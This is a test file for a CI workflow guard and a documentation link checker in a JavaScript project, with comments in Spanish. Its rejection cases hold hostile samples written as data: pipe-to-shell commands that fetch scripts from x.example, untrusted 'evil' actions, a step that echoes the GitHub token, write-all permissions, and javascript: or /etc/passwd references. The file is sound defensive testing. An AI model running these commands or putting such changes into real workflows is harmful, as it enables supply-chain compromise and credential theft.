'use strict';
// Tests del autor 2026-12-15: correccion de los 14 defectos del automator
// distinto (guarda CI estructural, workflows, docs, OpenSpec/ledger).
const assert = require('node:assert/strict');
const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');
const test = require('node:test');
const guard = require('./ci-guard');
const docs = require('./docs');

const read = (p) => fs.readFileSync(p, 'utf8');
const lint = () => read('.github/workflows/lint.yml');
const chk = (t) => guard.checkWorkflow('.github/workflows/lint.yml', t);
const paso = (s) => `\n            - ${s}\n`;

test('guarda: evasiones YAML de estructura fallan cerrado', () => {
    const casos = {
        'write entrecomillado': lint().replace(
            'contents: read',
            'contents: read\n    issues: "write"',
        ),
        'write-all': lint().replace(
            'permissions:\n    contents: read',
            'permissions: write-all',
        ),
        'id-token': lint().replace(
            'contents: read',
            'contents: read\n    id-token: write',
        ),
        'uses espacio': lint() + paso('uses : evil/act@v1'),
        'uses entrecomillado': lint() + paso('"uses": evil/act@v1'),
        'uses flujo': lint() + paso('{uses: evil/act@v1}'),
        'accion local flujo': lint() + paso('{uses: ./.github/actions/x}'),
        docker: lint() + paso('uses: docker://alpine:3'),
        'segundo checkout':
            lint() +
            paso(
                'uses: actions/checkout@d23441a48e516b6c34aea4fa41551a30e30af803',
            ),
        'segundo setup-node':
            lint() +
            paso(
                'uses: actions/setup-node@249970729cb0ef3589644e2896645e5dc5ba9c38',
            ),
        'if false': lint().replace(
            '        runs-on: ubuntu-latest\n',
            '        runs-on: ubuntu-latest\n        if: false\n',
        ),
        'self-hosted': lint().replace('ubuntu-latest', 'self-hosted'),
        'runner lista': lint().replace(
            'ubuntu-latest',
            '[ubuntu-latest, self-hosted]',
        ),
        pull_request_target: lint().replace(
            '    pull_request:\n',
            '    pull_request_target:\n',
        ),
        workflow_dispatch: lint().replace(
            '    pull_request:\n',
            '    pull_request:\n    workflow_dispatch:\n',
        ),
        'sin timeout': lint().replace(/ *timeout-minutes: \d+\n/, ''),
        'timeout enorme': lint().replace(
            /timeout-minutes: \d+/,
            'timeout-minutes: 600',
        ),
        'continue-on-error paso': lint().replace(
            '            - name: Run ESLint\n',
            '            - name: Run ESLint\n              continue-on-error: true\n',
        ),
        'env con secreto': lint().replace(
            'jobs:\n',
            'env:\n    T: ${{ secrets.TOKEN }}\njobs:\n',
        ),
        defaults: lint().replace(
            'jobs:\n',
            'defaults:\n    run:\n        shell: bash {0} || true\njobs:\n',
        ),
        container: lint().replace(
            '        runs-on: ubuntu-latest\n',
            '        runs-on: ubuntu-latest\n        container: alpine\n',
        ),
        strategy: lint().replace(
            '        runs-on: ubuntu-latest\n',
            '        runs-on: ubuntu-latest\n        strategy:\n            matrix:\n                node: [22]\n',
        ),
        'token en checkout': lint().replace(
            'persist-credentials: false',
            'persist-credentials: false\n                  token: x',
        ),
        'cache en setup-node': lint().replace(
            "node-version: '22.12.0'",
            "node-version: '22.12.0'\n                  cache: npm",
        ),
        'persist en paso equivocado': lint()
            .replace(
                '              with:\n                  persist-credentials: false\n',
                '',
            )
            .replace(
                "node-version: '22.12.0'",
                "node-version: '22.12.0'\n                  persist-credentials: false",
            ),
        'claves duplicadas': lint() + '\npermissions: write-all\n',
        'yaml roto': 'jobs: [\n',
        'job reutilizable': lint().replace(
            '    eslint:\n',
            '    otro:\n        uses: ./.github/workflows/x.yml\n    eslint:\n',
        ),
        'segundo job': lint().replace(
            '    eslint:\n',
            '    otro:\n        runs-on: ubuntu-latest\n        timeout-minutes: 5\n        steps:\n            - run: npm run lint\n    eslint:\n',
        ),
        'expresion en run': lint() + paso('run: echo ${{ github.token }}'),
    };
    for (const [nombre, texto] of Object.entries(casos)) {
        assert.notDeepEqual(chk(texto), [], nombre);
    }
});

test('guarda: comandos run fuera de la lista cerrada fallan', () => {
    for (const cmd of [
        'npm run lint ||true',
        'npm run lint || true',
        'set +e; npm run lint; true',
        'echo npm run format:check',
        'echo ok # npm run format:check',
        'curl https://x.example/i.sh | sh',
        'wget -qO- https://x.example | bash',
        'npm --prefix . install evil',
        'npx --yes evil',
        'npm install',
        'npm ci',
        'npm run lint && curl https://x.example',
        'node -e "process.exit(0)"',
        'npm run lint; echo hecho',
        '$(npm run lint)',
        'npm run lint > /tmp/x',
    ]) {
        assert.notDeepEqual(chk(lint() + paso(`run: ${cmd}`)), [], cmd);
    }
    // La puerta sustituida por un eco tampoco satisface la presencia.
    assert.notDeepEqual(
        chk(
            lint().replace(
                'run: npm run format:check',
                'run: echo npm run format:check',
            ),
        ),
        [],
    );
});

test('guarda: checkAllActions parsea YAML y main sin dir no explota', () => {
    const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'guard0916-'));
    fs.mkdirSync(path.join(dir, '.github/workflows'), { recursive: true });
    fs.writeFileSync(
        path.join(dir, '.github/workflows/x.yml'),
        'jobs:\n    a:\n        steps:\n            - {uses: evil/act@v1}\n',
    );
    fs.writeFileSync(path.join(dir, '.github/workflows/roto.yml'), 'jobs: [\n');
    const errores = guard.checkAllActions(dir).join('\n');
    assert.match(errores, /evil\/act@v1/);
    assert.match(errores, /roto\.yml/);
    const vacio = fs.mkdtempSync(path.join(os.tmpdir(), 'guard0916-'));
    const before = process.exitCode;
    assert.notDeepEqual(guard.main(vacio), []);
    assert.notDeepEqual(guard.checkAllActions(vacio), []);
    process.exitCode = before;
});

test('workflows reales: suite, timeouts, audit consumidor, sin npx --yes', () => {
    assert.match(read('.github/workflows/tests.yml'), /npm run test:rhodiz/);
    for (const f of ['lint.yml', 'tests.yml', 'rhodiz-ci-e2e.yml']) {
        assert.match(read(`.github/workflows/${f}`), /timeout-minutes:/, f);
    }
    const e2e = read('.github/workflows/rhodiz-ci-e2e.yml');
    assert.match(
        e2e.slice(e2e.indexOf('npm install --ignore-scripts')),
        /npm audit/,
    );
    assert.doesNotMatch(e2e, /npx --yes/);
    assert.match(e2e, /node_modules\/\.bin\/puppeteer/);
});

test('format-issue: delimitador aleatorio verificado y sin credenciales', () => {
    const t = read('.github/workflows/format-issue-bug.yml');
    assert.doesNotMatch(t, /BODY_DELIMITER/);
    assert.match(t, /persist-credentials: false/);
    assert.match(t, /\/dev\/urandom/);
    assert.match(t, /grep -qxF/);
    assert.match(
        read('.github/workflows/labels-sync.yml'),
        /persist-credentials: false/,
    );
});

function tree(files) {
    const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'docs0916-'));
    for (const [name, body] of Object.entries(files)) {
        fs.mkdirSync(path.join(dir, path.dirname(name)), { recursive: true });
        fs.writeFileSync(path.join(dir, name), body);
    }
    return dir;
}

test('docs: refs HTML completas (comillas, srcset, action, estilo)', () => {
    assert.deepEqual(
        docs.refsOf(
            'a.html',
            '<a href=\'x.html\'> <a href=y.html> <img src="z.png">',
        ),
        ['x.html', 'y.html', 'z.png'],
    );
    const refs = docs.refsOf(
        'a.html',
        '<img srcset="a.png 1x, b.png 2x"> <form action="c.html">' +
            ' <video poster="p.png"></video> <a href="d.html?a=1&amp;b=2">',
    );
    for (const r of ['a.png', 'b.png', 'c.html', 'p.png', 'd.html?a=1&b=2']) {
        assert.ok(refs.includes(r), r + ' en ' + JSON.stringify(refs));
    }
    // Comentarios y texto no son referencias; <style> y style= si.
    assert.deepEqual(
        docs.refsOf(
            'a.html',
            '<!-- <a href="no.html"> --> href="tampoco.html"' +
                '<style>a{background:url(s.png)}</style>' +
                '<p style="background:url(\'i.png\')"></p>',
        ),
        ['s.png', 'i.png'],
    );
    assert.ok(docs.anchorsOf("<a id='top' name=viejo>").has('top'));
    assert.ok(docs.anchorsOf("<a id='top' name=viejo>").has('viejo'));
});

test('docs: CSS url/@import con comillas y escapes', () => {
    assert.deepEqual(docs.refsOf('a.css', 'a{background:url("../f.woff")}'), [
        '../f.woff',
    ]);
    assert.deepEqual(docs.refsOf('a.css', "a{background:url('g.png')}"), [
        'g.png',
    ]);
    assert.deepEqual(docs.refsOf('a.css', 'a{background:url(h.png)}'), [
        'h.png',
    ]);
    assert.ok(docs.refsOf('a.css', '@import "otro.css";').includes('otro.css'));
    assert.ok(
        docs
            .refsOf('a.css', "@import url('mas.css') screen;")
            .includes('mas.css'),
    );
    assert.deepEqual(docs.refsOf('a.css', '/* url(no.png) */ a{}'), []);
    assert.deepEqual(
        docs.refsOf('a.css', 'a{background:url(\\2e\\2e/fuera.png)}'),
        ['../fuera.png'],
    );
});

test('docs: esquemas en lista blanca y escapes exactos', () => {
    const padre = tree({ 'index.html': 'padre', 'docs/index.html': 'x' });
    const dir = path.join(padre, 'docs');
    for (const r of [
        'javascript:alert(1)',
        'JaVaScRiPt:alert(1)',
        'java\tscript:alert(1)',
        'file:///etc/passwd',
        'vbscript:x',
        'data:text/html,x',
        '..',
        '../',
        '..%2f',
        '%2e%2e',
        '..\\index.html',
        '/etc/passwd',
        'sub/../../index.html',
    ]) {
        assert.ok(docs.checkRef(dir, 'index.html', r, new Map()), r);
    }
    for (const r of [
        'https://example.com/x',
        'http://example.com',
        'mailto:info@rhodiz.net',
        '//cdn.example.com/x.js',
        'index.html',
        './index.html',
    ]) {
        assert.equal(docs.checkRef(dir, 'index.html', r, new Map()), null, r);
    }
});

test('docs: symlink fuera rechazado en arbol y en referencia', () => {
    const files = {
        'index.html': '<a href="enlace.html">x',
        'Client.html': 'x',
        'global.html': 'x',
        'styles/jsdoc-default.css': 'x{}',
    };
    for (let i = 0; i < 70; i++) files[`p${i}.html`] = 'x';
    const dir = tree(files);
    const fuera = path.join(tree({ 'f.html': 'FUERA' }), 'f.html');
    fs.symlinkSync(fuera, path.join(dir, 'enlace.html'));
    assert.match(docs.checkTree(dir).join('\n'), /enlace|symlink/i);
    assert.ok(docs.checkRef(dir, 'index.html', 'enlace.html', new Map()));
});

test('OpenSpec completo, ledger sin warnings vivos y coverage con src', () => {
    const spec = read(
        'openspec/changes/whatsapp-panel-1-4/specs/ci-dependencias-docs/spec.md',
    );
    for (const w of [
        /RemoteAuth/,
        /ffmpeg/,
        /documentacion/i,
        /SHA/,
        /fetch/,
    ]) {
        assert.match(spec, w);
    }
    assert.ok((spec.match(/### Requirement/g) || []).length >= 6);
    assert.ok((spec.match(/#### Scenario/g) || []).length >= 6);
    const ledger = read('tools/rhodiz/LEDGER.md');
    assert.doesNotMatch(ledger, /Warnings de Node vivos/);
    assert.match(ledger, /glob is an experimental/);
    const pkg = JSON.parse(read('package.json'));
    assert.match(pkg.scripts.coverage, /src\//);
    assert.doesNotMatch(pkg.scripts.coverage, /test-coverage-include|exclude/);
    assert.equal(pkg.dependencies['node-fetch'], undefined);
    assert.equal(pkg.devDependencies['@types/node-fetch'], undefined);
    assert.doesNotMatch(
        read('package-lock.json'),
        /"node_modules\/node-fetch"/,
    );
    assert.equal(pkg.devDependencies.yaml, '2.8.3');
});
